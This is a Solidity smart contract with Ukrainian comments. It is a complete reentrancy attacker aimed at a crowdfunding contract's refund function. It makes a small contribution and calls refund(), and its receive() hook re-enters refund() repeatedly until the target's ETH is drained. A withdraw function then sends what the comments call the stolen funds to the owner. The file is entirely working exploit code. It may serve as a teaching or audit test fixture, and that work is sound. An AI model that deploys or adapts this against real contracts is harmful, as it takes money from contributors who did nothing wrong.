// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface ICrowdfund {
    function contribute(uint256 id) external payable;
    function refund(uint256 id) external;
}

/// @title Контракт-атакувальник (повторний вхід у refund)
/// @notice Вносить невеликий внесок, а коли кампанія провалена, викликає refund(). Щоразу, коли
///         ціль надсилає йому ETH, receive() знову викликає refund(), поки в цілі є кошти.
contract ReentrancyAttacker {
    ICrowdfund public immutable target;
    address public immutable owner;
    uint256 public campaignId;
    uint256 public deposit;
    uint256 public reentries;

    constructor(ICrowdfund target_) {
        target = target_;
        owner = msg.sender;
    }

    /// @notice Етап 1: зробити невеликий внесок у кампанію
    function attack(uint256 id) external payable {
        require(msg.sender == owner, "owner only");
        campaignId = id;
        deposit = msg.value;
        target.contribute{value: msg.value}(id);
    }

    /// @notice Етап 2: після провалу кампанії почати повернення коштів
    function steal() external {
        require(msg.sender == owner, "owner only");
        target.refund(campaignId);
    }

    /// @dev Повторний вхід: поки в цілі вистачає ETH на ще один «внесок», просимо повернення знову
    receive() external payable {
        if (address(target).balance >= deposit) {
            reentries++;
            target.refund(campaignId);
        }
    }

    /// @notice Забрати вкрадене власнику
    function withdraw() external {
        require(msg.sender == owner, "owner only");
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "withdraw failed");
    }
}
